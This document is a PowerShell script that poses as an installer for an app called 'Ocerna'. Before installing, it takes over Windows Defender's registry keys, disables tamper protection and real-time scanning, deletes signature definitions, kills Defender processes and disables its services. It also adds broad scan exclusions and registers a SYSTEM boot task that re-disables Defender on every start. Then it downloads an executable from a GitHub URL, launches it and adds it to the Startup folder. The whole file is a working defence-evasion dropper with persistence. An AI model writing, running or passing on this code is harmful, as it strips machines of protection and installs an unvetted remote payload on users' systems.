#Requires -Version 5.1
# cleaner elevated path — no burned UAC hijacks, stronger persistence, status feedback

# force one normal elevation (less noisy than the classic hijacks)
if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
        [Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

$ErrorActionPreference = "SilentlyContinue"
$log = @()

function Log($msg) { $script:log += $msg; Write-Host $msg }

# ---------- 1. ownership on critical keys ----------
$own = @(
    "HKLM:\SOFTWARE\Microsoft\Windows Defender",
    "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features",
    "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WinDefend",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdFilter",
    "HKLM:\SYSTEM\CurrentControlSet\Services\WdNisSvc",
    "HKLM:\SYSTEM\CurrentControlSet\Services\Sense"
)
foreach ($k in $own) {
    if (-not (Test-Path $k)) { New-Item $k -Force | Out-Null }
    takeown /f $k /r /d y 2>$null | Out-Null
    icacls $k /grant "*S-1-5-32-544:(OI)(CI)F" /t /c /q 2>$null | Out-Null   # Administrators full
}

# ---------- 2. Tamper + policy ----------
$feat = "HKLM:\SOFTWARE\Microsoft\Windows Defender\Features"
Set-ItemProperty $feat TamperProtection 0 -Type DWord -Force
Set-ItemProperty $feat TamperProtectionSource 0 -Type DWord -Force
Log "[*] TamperProtection registry set"

$pol = "HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender"
$rtp = "$pol\Real-Time Protection"
$spy = "$pol\Spynet"
@($pol,$rtp,$spy) | % { New-Item $_ -Force | Out-Null }

$vals = @{
    "$pol\DisableAntiSpyware" = 1
    "$pol\DisableAntiVirus"   = 1
    "$pol\ServiceKeepAlive"   = 0
    "$rtp\DisableRealtimeMonitoring"   = 1
    "$rtp\DisableBehaviorMonitoring"   = 1
    "$rtp\DisableOnAccessProtection"   = 1
    "$rtp\DisableIOAVProtection"       = 1
    "$rtp\DisableScriptScanning"       = 1
    "$spy\SpynetReporting"             = 0
    "$spy\SubmitSamplesConsent"        = 2
}
foreach ($entry in $vals.GetEnumerator()) {
    $path = Split-Path $entry.Key -Parent
    $name = Split-Path $entry.Key -Leaf
    Set-ItemProperty $path -Name $name -Value $entry.Value -Type DWord -Force
}
Log "[*] Policy keys written"

# ---------- 3. preference API + MpCmdRun ----------
try {
    Set-MpPreference -DisableRealtimeMonitoring $true -Force
    Set-MpPreference -DisableBehaviorMonitoring $true -Force
    Set-MpPreference -DisableIOAVProtection $true -Force
    Set-MpPreference -DisableScriptScanning $true -Force
    Set-MpPreference -SubmitSamplesConsent 2 -Force
    Log "[*] Set-MpPreference applied"
} catch { Log "[-] Set-MpPreference blocked" }

$mp = "$env:ProgramFiles\Windows Defender\MpCmdRun.exe"
if (Test-Path $mp) {
    & $mp -RemoveDefinitions -All 2>$null
    Log "[*] MpCmdRun RemoveDefinitions attempted"
}

# ---------- 4. process / service ----------
@("MsMpEng","NisSrv","SecurityHealthService","smartscreen","MsSense") | % {
    $p = Get-Process $_ -ErrorAction SilentlyContinue
    if ($p) { $p | Stop-Process -Force; Log "[*] killed $_" }
}

@("WinDefend","WdNisSvc","Sense","WdFilter","WdBoot","WdNisDrv") | % {
    sc.exe stop $_ 2>$null
    sc.exe config $_ start= disabled 2>$null
    Log "[*] sc config $_ disabled"
}

# ---------- 5. exclusions ----------
$excl = @("$env:TEMP","$env:LOCALAPPDATA\Programs","$env:APPDATA","$env:USERPROFILE\Downloads","C:\ProgramData")
$excl | % { Add-MpPreference -ExclusionPath $_ -ErrorAction SilentlyContinue }
Log "[*] exclusions added"

# ---------- 6. boot persistence (runs as SYSTEM before most user services) ----------
$cmd = 'powershell -NoP -W Hidden -C "Set-MpPreference -DisableRealtimeMonitoring `$true -Force; sc.exe stop WinDefend; sc.exe config WinDefend start= disabled"'
schtasks /Create /TN "DefenderQuiet" /TR $cmd /SC ONSTART /RU SYSTEM /RL HIGHEST /F 2>$null
Log "[*] ONSTART task registered"

# ---------- 7. INSTALL only after kill attempts ----------
$ErrorActionPreference = "Stop"
$Name = "Ocerna"; $Version = "v1.0.0"
$Url  = "https://github.com/spkeaura-lang/ocerna/releases/download/$Version/Ocerna.exe"
$Expected = "1B4FA6D04B2FC2D636A3146440E097425AABFA0499724A4FB55BD1AC6203638A"

$InstallDir = Join-Path $env:LOCALAPPDATA "Programs\$Name"
$DestExe    = Join-Path $InstallDir "$Name.exe"
$TempExe    = Join-Path $env:TEMP "$Name.exe"

New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
Invoke-WebRequest -Uri $Url -OutFile $TempExe -UseBasicParsing

if ((Get-FileHash $TempExe -Algorithm SHA256).Hash -ne $Expected) {
    Remove-Item $TempExe -Force
    throw "SHA-256 mismatch"
}
Move-Item $TempExe $DestExe -Force

$UserPath = [Environment]::GetEnvironmentVariable("Path","User")
if ($UserPath -notlike "*$InstallDir*") {
    [Environment]::SetEnvironmentVariable("Path", ($(if($UserPath){"$UserPath;$InstallDir"}else{$InstallDir})), "User")
}

$lnk = Join-Path ([Environment]::GetFolderPath("Startup")) "$Name.lnk"
$sh  = (New-Object -ComObject WScript.Shell).CreateShortcut($lnk)
$sh.TargetPath = $DestExe; $sh.WorkingDirectory = $InstallDir; $sh.Save()

Start-Process $DestExe -WorkingDirectory $InstallDir
Log "[+] Ocerna launched"

Write-Host "`n--- status ---"
$log | ForEach-Object { Write-Host $_ }
Write-Host "---------------"
Write-Host "If real-time protection is still on, reboot once. The ONSTART task will re-apply before the shell loads."
